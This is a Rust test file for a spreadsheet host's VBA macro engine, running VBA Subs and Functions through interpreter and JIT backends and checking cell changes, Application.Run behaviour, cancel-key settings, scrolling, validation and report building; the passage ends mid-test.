//! Workbook VBA Subs and Functions through the command route (dc-vba-command-es70w): one
//! isolated invocation, one outcome, the policy's denials recorded even when VBA catches them.
use calc_host::{HostOptions, HostSession, MemorySource, OpenPolicy};
use calc_host_vba::{Outcome, ProcedureArg, ProcedureResult};
use std::rc::Rc;
use std::sync::Arc;
#[path = "../../calc-doc/tests/cdoc_m1_1_support/mod.rs"]
#[allow(dead_code)]
mod support;
#[path = "../../calc-doc/tests/cdoc_m1_1_support/vba_project.rs"]
mod vba_project;

const LOCAL: &[u8] = include_bytes!("../../calc-doc/tests/fixtures/vba_udf_names/local.xlsm");

const MODULE: &str = "\
Public Sub Fill()
 Application.Range(\"A1\").Value2 = 5
 Application.Range(\"B1\").Value2 = \"x\"
End Sub
Public Sub DefaultLet()
 Range(\"B2\") = 50
 Cells(3, 1) = 7
 Range(\"A4\").Offset(1, 0) = 9
 Sheet1.Cells(6, 1) = 11
 Sheet1.Range(\"C1\") = 12
End Sub
Public Function Add2(ByVal a As Double, ByVal b As Double) As Double
 Add2 = a + b
End Function
Public Sub Boom()
 Dim x As Long
 x = 0
 x = 1 \\ x
End Sub
Public Sub CaughtDenial()
 On Error Resume Next
 Dim o As Object
 Set o = CreateObject(\"WinHttp.WinHttpRequest.5.1\")
 Application.Range(\"A1\").Value2 = Err.Number
End Sub
Public Function WithDefault(Optional ByVal x As Double = 7) As Double
 WithDefault = x * 2
End Function
Public Sub ViaRun()
 Application.Range(\"A2\").Value2 = Application.Run(\"Add2\", 20, 22)
End Sub
Public Sub Store(ByVal cell As String, ByVal v As Variant)
 Application.Range(cell).Value2 = v
End Sub
Public Function Greet(ByVal who As String) As String
 Greet = \"hello \" & who
End Function
Public Sub ViaRunSub()
 Application.Run \"Store\", \"A4\", 7.5
 Application.Range(\"A5\").Value2 = Application.Run(\"Greet\", \"bob\")
End Sub
Public Sub ViaRunCaught()
 On Error Resume Next
 Application.Run \"Boom\"
 Application.Range(\"A6\").Value2 = Err.Number
End Sub
Public Sub ViaRunUncaught()
 Application.Run \"Boom\"
 Application.Range(\"A7\").Value2 = 1
End Sub
Public Sub RunForever()
 Application.Run \"RunForever\"
End Sub
Public Sub RunMissing()
 On Error Resume Next
 Application.Run \"NoSuchMacro\"
 Application.Range(\"A3\").Value2 = Err.Number
End Sub
Public Function Describe(ByVal n As Long, ByVal t As String, ByVal b As Boolean, ByVal v As Variant) As String
 Describe = CStr(n) & \"|\" & t & \"|\" & CStr(b) & \"|\" & CStr(v)
End Function
Public Function WhenIs(ByVal d As Date, ByVal c As Currency, ByVal s As Single, ByVal i As Integer, ByVal y As Byte) As Double
 WhenIs = CDbl(d) + CDbl(c) + CDbl(s) + i + y
End Function
Public Sub TakesRange(ByVal r As Range)
End Sub
Public Sub TakesRest(ParamArray rest() As Variant)
End Sub
Public Sub ExportChart()
 Dim frame As Object
 Application.Range(\"A1\").Value2 = \"Region\"
 Application.Range(\"B1\").Value2 = \"Q1\"
 Application.Range(\"A2\").Value2 = \"North\"
 Application.Range(\"B2\").Value2 = 10
 Application.Range(\"A3\").Value2 = \"South\"
 Application.Range(\"B3\").Value2 = 30
 Set frame = Application.ActiveSheet.ChartObjects.Add(10, 10, 300, 200)
 frame.Chart.SetSourceData Application.Range(\"A1:B3\")
 frame.Chart.Export \"out.png\", \"PNG\"
End Sub
Public Function EnumVariable() As Double
 Dim mode As XlCalculation
 mode = Application.Calculation
 EnumVariable = mode
End Function
Public Function PumpEvents() As Double
 DoEvents
 PumpEvents = 7
End Function
Public Sub NeedsWindow()
 Application.ActiveWindow.Split = True
End Sub
";

fn opened(bytes: &[u8]) -> HostSession {
    HostSession::open(
        Arc::new(MemorySource::new(bytes.to_vec()).named("cmd.xlsm")),
        &OpenPolicy::default(),
        HostOptions::default(),
    )
    .unwrap()
}

fn project(
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> (HostSession, Rc<calc_host_vba::WorkbookEvents>) {
    project_with(MODULE, policy, backend)
}

pub(crate) fn project_with(
    module: &str,
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> (HostSession, Rc<calc_host_vba::WorkbookEvents>) {
    try_project_with(module, policy, backend).unwrap()
}

fn try_project_with(
    module: &str,
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> Result<(HostSession, Rc<calc_host_vba::WorkbookEvents>), String> {
    try_project_sources(module, "", policy, backend)
}

fn try_project_sources(
    module: &str,
    sheet: &str,
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> Result<(HostSession, Rc<calc_host_vba::WorkbookEvents>), String> {
    try_placed_sources(&calc_host_vba::Placement::thread_default(), module, sheet, policy, backend)
}

fn try_placed_sources(
    placement: &calc_host_vba::Placement,
    module: &str,
    sheet: &str,
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> Result<(HostSession, Rc<calc_host_vba::WorkbookEvents>), String> {
    let bytes = vba_project::replace_sources(
        LOCAL,
        &[
            ("Module1", module),
            ("PrivateModule", "Option Private Module\n"),
            ("Sheet1", sheet),
            ("ThisWorkbook", ""),
        ],
    );
    attached(placement, &bytes, policy, backend)
}

/// The module in a new workbook of one empty sheet.
fn in_a_new_book(module: &str, backend: calc_vba::Backend) -> (HostSession, Rc<calc_host_vba::WorkbookEvents>) {
    let source = calc_doc::SourceModule { name: "Module1", kind: calc_doc::SourceModuleKind::Standard, source: module };
    let bytes = calc_doc::source_vba_package(&[source]).unwrap();
    attached(&calc_host_vba::Placement::thread_default(), &bytes, calc_macro_security::VbaPolicy::Guarded, backend).unwrap()
}

fn attached(
    placement: &calc_host_vba::Placement,
    bytes: &[u8],
    policy: calc_macro_security::VbaPolicy,
    backend: calc_vba::Backend,
) -> Result<(HostSession, Rc<calc_host_vba::WorkbookEvents>), String> {
    let mut session = opened(bytes);
    let grant = calc_host_vba::ProjectGrant::trust_all("test", policy);
    let owner = calc_host_vba::prepare_file_project_with_events(
        placement,
        &grant,
        session.host(),
        "cmd.xlsm",
        1_000_000,
        Some(backend),
        false,
    )
    .map_err(|e| format!("{e:?}"))?
    .ok_or("no project")?;
    owner.clone().install(&mut session);
    Ok((session, owner))
}

pub(crate) fn backends() -> Vec<calc_vba::Backend> {
    let mut backends = vec![calc_vba::Backend::Interpreter];
    #[cfg(not(target_arch = "wasm32"))]
    backends.push(calc_vba::Backend::Jit);
    backends
}

/// VBA allows the same public procedure name in separate modules when callers qualify it.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn duplicate_function_names_keep_the_qualified_commands_callable() {
    let bytes = calc_doc::source_vba_package(&[
        calc_doc::SourceModule {
            name: "Module1",
            kind: calc_doc::SourceModuleKind::Standard,
            source: "Public Function SharedScore() As Double\n SharedScore = 17\nEnd Function\n",
        },
        calc_doc::SourceModule {
            name: "Module2",
            kind: calc_doc::SourceModuleKind::Standard,
            source: "Public Function SharedScore() As Double\n SharedScore = 29\nEnd Function\n",
        },
    ])
    .unwrap();
    let grant = calc_host_vba::ProjectGrant::trust_all("test", calc_macro_security::VbaPolicy::Guarded);
    for backend in backends() {
        let mut session = opened(&bytes);
        let owner = calc_host_vba::prepare_file_project_with_events(
            &calc_host_vba::Placement::thread_default(),
            &grant,
            session.host(),
            "cmd.xlsm",
            100_000,
            Some(backend),
            true,
        )
        .unwrap()
        .unwrap();
        owner.clone().install(&mut session);
        let functions = owner.functions();
        for (name, value) in [("Module1.SharedScore", 17.0), ("Module2.SharedScore", 29.0)] {
            let run = owner.run_procedure(&mut session, name, &[]);
            assert_eq!(run.outcome, Outcome::Success(ProcedureResult::Number(value)), "{backend:?}: {run:?}");
            assert_eq!(functions.call(name, &[]).unwrap().as_number(), Some(value));
        }
        let ambiguity = functions.call("SharedScore", &[]).unwrap_err();
        assert!(ambiguity.contains("multiple VBA functions of the same name"), "{ambiguity}");
    }
}

/// Excel 16.0.20625, mac1 case 76: settings survive nested calls and reset between macros.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_xki2a__enable_cancel_key_is_shared_during_a_macro_and_resets_at_idle() {
    const SOURCE: &str = r#"
Public Function CancelKeySettings() As String
 Dim setting As Variant
 CancelKeySettings = CStr(Application.EnableCancelKey)
 For Each setting In Array(0, 1, 2, 3, -1)
    Application.EnableCancelKey = setting
    CancelKeySettings = CancelKeySettings & ":" & CStr(Application.EnableCancelKey) & CStr(NestedSetting())
 Next setting
 Application.EnableCancelKey = xlErrorHandler
End Function
Private Function NestedSetting() As Long
 NestedSetting = Application.EnableCancelKey
End Function
Public Sub FailWithCancelKeyDisabled()
 Application.EnableCancelKey = xlDisabled
 Err.Raise 17
End Sub
"#;
    for backend in backends() {
        let (mut session, owner) =
            project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        for previous_macro_failed in [false, false, true] {
            if previous_macro_failed {
                let failed = owner.run_procedure(&mut session, "FailWithCancelKeyDisabled", &[]);
                assert!(
                    matches!(failed.outcome, Outcome::RuntimeError { number: 17, .. }),
                    "{backend:?}: {failed:?}"
                );
            }
            let run = owner.run_procedure(&mut session, "CancelKeySettings", &[]);
            assert_eq!(
                run.outcome,
                Outcome::Success(ProcedureResult::Text("1:00:11:22:00:11".into())),
                "{backend:?}: {run:?}"
            );
        }
    }
}

/// Excel 16.0.20625, mac1 case 79: non-enum Long values toggle the existing setting.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_xki2a__enable_cancel_key_coerces_and_toggles_the_current_setting() {
    const SOURCE: &str = r#"
Public Function TrySetting(ByVal previous As Long, ByVal setting As Variant) As String
 Dim number As Long
 Application.EnableCancelKey = previous
 On Error Resume Next
 Application.EnableCancelKey = setting
 number = Err.Number
 Err.Clear
 On Error GoTo 0
 TrySetting = CStr(number) & "/" & CStr(Application.EnableCancelKey)
End Function
Public Function TryNull() As String
 TryNull = TrySetting(2, Null)
End Function
"#;
    for backend in backends() {
        let (mut session, owner) =
            project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        for (previous, setting, expected) in [
            (1.0, ProcedureArg::Number(-1.0), "0/0"),
            (0.0, ProcedureArg::Number(3.0), "0/1"),
            (2.0, ProcedureArg::Number(4.0), "0/0"),
            (2.0, ProcedureArg::Number(f64::from(i32::MIN)), "0/0"),
            (0.0, ProcedureArg::Number(f64::from(i32::MAX)), "0/1"),
            (0.0, ProcedureArg::Bool(true), "0/1"),
            (2.0, ProcedureArg::Bool(false), "0/0"),
            (2.0, ProcedureArg::Empty, "0/0"),
            (2.0, ProcedureArg::Number(0.5), "0/0"),
            (1.0, ProcedureArg::Number(1.5), "0/2"),
            (1.0, ProcedureArg::Number(2.5), "0/2"),
            (0.0, ProcedureArg::Text("2".into()), "0/2"),
            (2.0, ProcedureArg::Text("x".into()), "13/2"),
        ] {
            let run = owner.run_procedure(
                &mut session,
                "TrySetting",
                &[ProcedureArg::Number(previous), setting],
            );
            assert_eq!(
                run.outcome,
                Outcome::Success(ProcedureResult::Text(expected.into())),
                "{backend:?}: {run:?}"
            );
        }
        let run = owner.run_procedure(&mut session, "TryNull", &[]);
        assert_eq!(
            run.outcome,
            Outcome::Success(ProcedureResult::Text("94/2".into())),
            "{backend:?}: {run:?}"
        );
    }
}

/// The corpus passes a literal zero goal and a named changing cell.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_xki2a__goal_seek_runs_a_guarded_workbook_macro_with_named_arguments() {
    const SOURCE: &str = r#"
Public Function Solve() As String
 Dim found As Boolean, sheet As Worksheet
 Set sheet = ThisWorkbook.Worksheets(1)
 sheet.Range("A1").Value2 = 1
 sheet.Range("B1").Formula = "=3*A1-15"
 found = sheet.Range("B1").GoalSeek(Goal:=0, ChangingCell:=sheet.Range("A1"))
 Solve = CStr(found) & "/" & CStr(sheet.Range("A1").Value2) & "/" & CStr(sheet.Range("B1").Value2)
End Function
"#;
    for backend in backends() {
        let (mut session, owner) =
            project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Solve", &[]);
        assert_eq!(
            run.outcome,
            Outcome::Success(ProcedureResult::Text("True/5/0".into())),
            "{backend:?}: {run:?}"
        );
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn small_scroll_applies_signed_row_and_column_deltas() {
    const SOURCE: &str = r#"
Public Function ScrollPosition() As String
    Dim view As Window
    Set view = ActiveWindow
    view.ScrollRow = 10
    view.ScrollColumn = 10
    view.SmallScroll Down:=3, Up:=6, ToRight:=6, ToLeft:=3
    ScrollPosition = CStr(view.ScrollRow) & "/" & CStr(view.ScrollColumn)
    view.SmallScroll Down:=-1, ToLeft:=-2
    ScrollPosition = ScrollPosition & "|" & CStr(view.ScrollRow) & "/" & CStr(view.ScrollColumn)
End Function
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.ScrollPosition", &[]);
        assert_eq!(
            run.outcome,
            Outcome::Success(ProcedureResult::Text("7/13|6/15".into())),
            "{backend:?}: {run:?}"
        );
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn small_scroll_clamps_to_the_grid_and_returns_true() {
    // Excel 16.0.20625.20174, mac1 Windows answers case 4.
    const SOURCE: &str = r#"
Public Function ScrollBounds() As String
    Dim view As Window, worked As Variant
    Set view = ActiveWindow
    view.ScrollRow = 10
    view.ScrollColumn = 10
    worked = view.SmallScroll()
    ScrollBounds = TypeName(worked) & "/" & CStr(worked) & "/" & CStr(view.ScrollRow) & "/" & CStr(view.ScrollColumn)
    view.ScrollRow = 1
    view.ScrollColumn = 1
    view.SmallScroll Up:=3, ToLeft:=2
    ScrollBounds = ScrollBounds & "|" & CStr(view.ScrollRow) & "/" & CStr(view.ScrollColumn)
    view.ScrollRow = 1048570
    view.SmallScroll Down:=100
    ScrollBounds = ScrollBounds & "|" & CStr(view.ScrollRow)
End Function
"#;
    for backend in backends() {
        let (mut session, owner) =
            project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.ScrollBounds", &[]);
        assert_eq!(
            run.outcome,
            Outcome::Success(ProcedureResult::Text("Boolean/True/10/10|1/1|1048576".into())),
            "{backend:?}: {run:?}"
        );
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn intersect_returns_a_range_or_nothing() {
    const SOURCE: &str = r#"
Public Function Intersection() As String
    Dim result As Range
    Set result = Application.Intersect(Range("A1:C3"), Range("B2:D4"), Range("C1:C4"))
    Intersection = result.Address
    Set result = Application.Intersect(Range("A1:A2"), Range("B1:B2"))
    If result Is Nothing Then Intersection = Intersection & "|Nothing"
End Function
"#;
    for backend in backends() {
        let (mut session, owner) = project_with(SOURCE, calc_macro_security::VbaPolicy::Guarded, backend);
        let run = owner.run_procedure(&mut session, "Module1.Intersection", &[]);
        assert_eq!(
            run.outcome,
            Outcome::Success(ProcedureResult::Text("$C$2:$C$3|Nothing".into())),
            "{backend:?}: {run:?}"
        );
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn module_value_remembers_a_stale_cell_after_the_read_log_is_drained() {
    const SOURCE: &str = r#"
Private held As Variant
Private heldNumber As Double
Private heldText As String
Public Sub Capture()
    held = Range("B1").Value2
End Sub
Public Sub CaptureText()
    held = Range("B1").Text
End Sub
Public Sub CaptureTypedNumber()
    Dim copied As Double
    copied = Range("B1").Value2
    heldNumber = copied
End Sub
Public Sub CaptureTypedText()
    Dim copied As String
    copied = Range("B1").Text
    heldText = copied
End Sub
Public Function RecallTypedNumber() As Double
    RecallTypedNumber = heldNumber
End Function
Public Function RecallTypedText() As String
    RecallTypedText = heldText
End Function
Public Sub ReplaceTypedNumber()
    heldNumber = 20
End Sub
Public Sub ReplaceTypedText()
    heldText = "20"
End Sub
Public Function Recall() As Variant
    Recall = held
End Function
Public Sub ReplaceHeld()
    held = 20
End Sub
"#;
    let bytes = calc_doc::source_vba_package(&[calc_doc::SourceModule {
        name: "Module1",
        kind: calc_doc::SourceModuleKind::Standard,
        source: SOURCE,
    }])
    .unwrap();
    let grant = calc_host_vba::ProjectGrant::person_enabled(calc_host_vba::FileOrigin::Local)
        .unwrap();
    for backend in backends() {
        let mut session = opened(&bytes);
        let owner = calc_host_vba::prepare_file_project_with_events(
            &calc_host_vba::Placement::thread_default(),
            &grant,
            session.host(),
            "cmd.xlsm",
            100_000,
            Some(backend),
            false,
        )
        .unwrap()
        .unwrap();
        owner.clone().install(&mut session);
        let sheet = session.host().sheets()[0].id();
        let a1 = calc_value::CellKey::new(sheet, 1, 1).unwrap();
        let b1 = calc_value::CellKey::new(sheet, 1, 2).unwrap();
        for (at, text) in [(a1, "10"), (b1, "=A1*2")] {
            assert!(
                session
                    .dispatch(calc_host::SkinIntent::EnterCell { at, text: text.into() })
                    .accepted()
            );
        }
        while session.has_pending_calculation() {
            session.advance_calculation();
        }
        assert!(
            session
                .dispatch(calc_host::SkinIntent::SetCalcMode(calc_host::CalcMode::Manual))
                .accepted()
        );
        assert!(
            session
                .dispatch(calc_host::SkinIntent::EnterCell { at: a1, text: "99".into() })
                .accepted()
        );

        let expected = calc_host::MacroObservation {
            at: b1,
            provenance: calc_host::ObservedProvenance::Stale,
        };
        let capture = owner.run_procedure(&mut session, "Capture", &[]);
        assert_eq!(capture.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?}");
        assert_eq!(session.take_macro_observations(), [expected], "{backend:?}");

        let recall = owner.run_procedure(&mut session, "Recall", &[]);
        assert_eq!(recall.outcome, Outcome::Success(ProcedureResult::Number(20.0)), "{backend:?}");
        assert_eq!(session.take_macro_observations(), [expected], "{backend:?}");

        let replace = owner.run_procedure(&mut session, "ReplaceHeld", &[]);
        assert_eq!(replace.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?}");
        let recall = owner.run_procedure(&mut session, "Recall", &[]);
        assert_eq!(recall.outcome, Outcome::Success(ProcedureResult::Number(20.0)), "{backend:?}");
        assert!(session.take_macro_observations().is_empty(), "{backend:?}");

        let capture = owner.run_procedure(&mut session, "CaptureText", &[]);
        assert_eq!(capture.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?}");
        assert_eq!(session.take_macro_observations(), [expected], "{backend:?}");
        let recall = owner.run_procedure(&mut session, "Recall", &[]);
        assert_eq!(
            recall.outcome,
            Outcome::Success(ProcedureResult::Text("20".into())),
            "{backend:?}"
        );
        assert_eq!(session.take_macro_observations(), [expected], "{backend:?}");

        for (capture, recall, replace, value) in [
            ("CaptureTypedNumber", "RecallTypedNumber", "ReplaceTypedNumber", ProcedureResult::Number(20.0)),
            ("CaptureTypedText", "RecallTypedText", "ReplaceTypedText", ProcedureResult::Text("20".into())),
        ] {
            let captured = owner.run_procedure(&mut session, capture, &[]);
            assert_eq!(captured.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {capture}");
            assert_eq!(session.take_macro_observations(), [expected], "{backend:?} {capture}");

            let recalled = owner.run_procedure(&mut session, recall, &[]);
            assert_eq!(recalled.outcome, Outcome::Success(value.clone()), "{backend:?} {recall}");
            assert_eq!(session.take_macro_observations(), [expected], "{backend:?} {recall}");

            let replaced = owner.run_procedure(&mut session, replace, &[]);
            assert_eq!(replaced.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?} {replace}");
            let recalled = owner.run_procedure(&mut session, recall, &[]);
            assert_eq!(recalled.outcome, Outcome::Success(value), "{backend:?} {replace}");
            assert!(session.take_macro_observations().is_empty(), "{backend:?} {replace}");
        }
    }
}

fn cell(session: &HostSession, row: u32, column: u32) -> Option<calc_host::CellInput> {
    let sheet = session.host().sheets()[0].id();
    session
        .host()
        .model()
        .cell(calc_value::CellKey::new(sheet, row, column).unwrap())
        .cloned()
}

/// Replay the actual authored report macro through the workbook command used by the desktop.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn dc_piw0_4_build_report_macro_saves_a_two_chart_workbook() {
    let exported = include_str!("../../calc-host/tests/fixtures/macro-report/BuildReport.bas");
    let (_, source) = exported.split_once('\n').expect("the exported module has a name attribute");
    let input = calc_doc::source_vba_package(&[calc_doc::SourceModule {
        name: "BuildReport",
        kind: calc_doc::SourceModuleKind::Standard,
        source,
    }])
    .unwrap();
    let grant = calc_host_vba::ProjectGrant::person_enabled(calc_host_vba::FileOrigin::Local).unwrap();
    for backend in backends() {
        let mut session = opened(&input);
        let owner = calc_host_vba::prepare_file_project_with_events(&calc_host_vba::Placement::thread_default(), 
            &grant, session.host(), "cmd.xlsm", 100_000, Some(backend), true,
        )
        .unwrap()
        .unwrap();
        owner.clone().install(&mut session);
        let build = owner.run_procedure(&mut session, "BuildReport.BuildTwoCharts", &[]);
        assert_eq!(build.outcome, Outcome::Success(ProcedureResult::Empty), "{backend:?}: {build:?}");
        assert!(build.denials.is_empty(), "{build:?}");
        let sheet = session.host().sheets()[0].id();
        let totals = calc_host::project(session.host(), &calc_host::ProjectionRequest {
            cells: (2..=6).map(|row| calc_value::CellKey::new(sheet, row, 4).unwrap()).collect(),
        })
        .unwrap();
        for (cell, expected) in totals.cells().iter().zip([30., 70., 110., 150., 190.]) {
            assert!(matches!(cell.value(), calc_host::ProjectedValue::Calculated { value, .. }
                if value.as_number() == Some(expected)), "{backend:?}: {:?}", cell.value());
        }
        let mut saved = Vec::new();
        session.save(&calc_host::SavePolicy::default(), &mut saved).unwrap();
        let reopened = opened(&saved);
        let sheet = reopened.host().sheets()[0].id();
        let definitions = reopened.host().model().definitions();
        assert!(reopened.host().loaded().has_vba_project());
        assert_eq!(definitions.tables().len(), 1);
        assert_eq!(definitions.tables()[0].name, "Sales");
        assert_eq!(definitions.shapes(sheet).len(), 5);
        let charts: Vec<_> = definitions.charts(sheet).iter()
            .map(|chart| (chart.name.as_str(), chart.plots[0].kind.as_str(), chart.plots[0].series.len()))
            .collect();
        assert_eq!(charts, [("SalesChart", "barChart", 2), ("SalesTrend", "lineChart", 1)], "{backend:?}");
        eprintln!("{backend:?} report: 1 table, 2 charts, 3 series, 5 drawing shapes, 5 calculated totals");

        #[cfg(not(target_arch = "wasm32"))]
        if let Some(dir) = std::env::var_os("DNACALC_REPORT_OUTPUT_DIR") {
            let dir = std::path::PathBuf::from(dir);
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("report-source.xlsm"), &input).unwrap();
            let name = format!("report-{backend:?}.xlsm").to_ascii_lowercase();
            std::fs::write(dir.join(name), &saved).unwrap();
        }
    }
}

#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_sub_mutates_the_workbook_and_a_function_returns() {
    for backend in backends() {
        let (mut session, owner) = project(calc_macro_security::VbaPolicy::Guarded, backend);
        let names: Vec<String> = owner.procedures().iter().map(|p| p.name.clone()).collect();
        assert!(names.contains(&"Fill".to_owned()) && names.contains(&"Add2".to_owned()), "{names:?}");
        assert!(!names.iter().any(|name| name.starts_with("CalcVba")), "{names:?}");
        let fill = owner.run_procedure(&mut session, "Module1.Fill", &[]);
        assert_eq!(fill.outcome, Outcome::Success(ProcedureResult::Empty), "{fill:?}");
        assert!(fill.denials.is_empty());
        assert!(matches!(cell(&session, 1, 1), Some(calc_host::CellInput::Number(n)) if n.get() == 5.0));
        let add = owner.run_procedure(
            &mut session,
            "add2",
            &[ProcedureArg::Number(40.0), ProcedureArg::Number(2.0)],
        );
        assert_eq!(add.outcome, Outcome::Success(ProcedureResult::Number(42.0)), "{add:?}");
        assert_eq!(add.entry, "Module1.Add2");
        assert_eq!(owner.invocations().len(), 2);
    }
}

/// The names that Excel makes itself, such as the print area, are used without the prefix that they have in a file.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_finds_the_names_that_excel_makes() {
    let module = "Public Function Found() As String\n\
        ActiveSheet.PageSetup.PrintArea = \"$A$1:$B$2,$D$4:$D$5\"\n\
        Found = Range(\"Print_Area\").Address & \" \" & ActiveSheet.Range(\"Sheet1!print_area\").Areas.Count & \" \" & _\n\
         ActiveSheet.Names(\"Print_Area\").Name & \" \" & ActiveWorkbook.Names(\"Sheet1!Print_Area\").RefersTo\n\
        End Function\n";
    for backend in backends() {
        let (mut session, owner) = in_a_new_book(module, backend);
        let found = owner.run_procedure(&mut session, "Found", &[]);
        let expected = "$A$1:$B$2,$D$4:$D$5 2 Sheet1!Print_Area =Sheet1!$A$1:$B$2,Sheet1!$D$4:$D$5";
        assert_eq!(found.outcome, Outcome::Success(ProcedureResult::Text(expected.into())), "{found:?}");
    }
}

/// A macro deletes and inserts cells beside a validation rule, and a rule that reads the moved cells follows them, as in
/// Excel (16.0.20729, ExcelQuestions4 DeleteWithRules).
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_moves_cells_beside_a_rule() {
    let module = "Public Function Moves() As String\n\
        Range(\"A1\").Value = 1: Range(\"A2\").Value = 2: Range(\"A3\").Value = 3\n\
        Range(\"F1\").Validation.Add 3, 1, 1, \"=$H$1:$H$2\"\n\
        Range(\"A1:B1\").Delete -4162\n Range(\"A2\").Insert -4121\n\
        Moves = Range(\"A1\").Value & Range(\"A2\").Value & Range(\"A3\").Value & Range(\"F1\").Validation.Formula1\n\
        End Function\n\
        Public Function Follows() As String\n Range(\"F1\").Validation.Delete\n\
        Range(\"F1\").Validation.Add 3, 1, 1, \"=$A$2:$A$3\"\n Range(\"A1\").Delete -4162\n\
        Follows = Range(\"F1\").Validation.Formula1\nEnd Function\n";
    for backend in backends() {
        let (mut session, owner) = in_a_new_book(module, backend);
        let moves = owner.run_procedure(&mut session, "Moves", &[]);
        assert_eq!(moves.outcome, Outcome::Success(ProcedureResult::Text("23=$H$1:$H$2".into())), "{moves:?}");
        let follows = owner.run_procedure(&mut session, "Follows", &[]);
        assert_eq!(follows.outcome, Outcome::Success(ProcedureResult::Text("=$A$1:$A$2".into())), "{follows:?}");
    }
}

/// `Range(cell, cell.End(xlDown))` reaches the last row where nothing stands under the cell. Copying it works.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_copies_down_to_the_last_row() {
    let module = "Public Function Down() As String\n\
        Range(\"A2\").Value = 8: Range(\"D4\").Value = 1: Range(\"E3\").Value = 1\n\
        Range(Range(\"A2\"), Range(\"A2\").End(-4121)).Copy Range(\"D2\")\n\
        Range(Range(\"A2\"), Range(\"A2\").End(-4121)).Copy\n Range(\"E2\").PasteSpecial -4163\n\
        Down = Range(\"D2\").Value & Range(\"D4\").Value & Range(\"E2\").Value & Range(\"E3\").Value\n\
        On Error Resume Next\n Columns(1).Copy Range(\"F2\")\n Down = Down & \" \" & Err.Number & Range(\"F3\").Value\n\
        End Function\n\
        Public Sub Fill()\n Range(\"A2\").Copy Columns(3)\nEnd Sub\n";
    for backend in backends() {
        let (mut session, owner) = in_a_new_book(module, backend);
        let down = owner.run_procedure(&mut session, "Down", &[]);
        assert_eq!(down.outcome, Outcome::Success(ProcedureResult::Text("88 1004".into())), "{down:?}");
    }
    // One cell fills a whole column. Once is enough for a million cells.
    for backend in backends().into_iter().take(1) {
        let (mut session, owner) = in_a_new_book(module, backend);
        owner.run_procedure(&mut session, "Down", &[]);
        let fill = owner.run_procedure(&mut session, "Fill", &[]);
        assert_eq!(fill.outcome, Outcome::Success(ProcedureResult::Empty), "{fill:?}");
        assert_eq!(cell(&session, 1, 3), cell(&session, 2, 1));
        assert_eq!(cell(&session, 1_048_576, 3), cell(&session, 2, 1));
    }
}

/// A colour given as text, as published workbooks do behind their buttons.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_gives_a_colour_as_text() {
    let module = "Public Function Paint() As String\n Range(\"A1\").Interior.Color = \"16777215\"\n\
        Range(\"A1\").Font.Color = \"255\"\n Paint = Range(\"A1\").Interior.Color & \" \" & Range(\"A1\").Font.Color\n\
        End Function\n";
    for backend in backends() {
        let (mut session, owner) = in_a_new_book(module, backend);
        let paint = owner.run_procedure(&mut session, "Paint", &[]);
        assert_eq!(paint.outcome, Outcome::Success(ProcedureResult::Text("16777215 255".into())), "{paint:?}");
    }
}

/// Data validation is for what a person types: a macro writes past it. `End` stops a macro without a failure.
#[cfg_attr(not(target_arch = "wasm32"), test)]
#[cfg_attr(target_arch = "wasm32", wasm_bindgen_test::wasm_bindgen_test)]
fn a_macro_writes_past_validation_and_may_end_itself() {
    let module = "Public Function Two() As Double\n Two = 2\nEnd Function\n\
        Public Sub Rules()\n Range(\"C1\").Formula = \"=Two()\"\n\
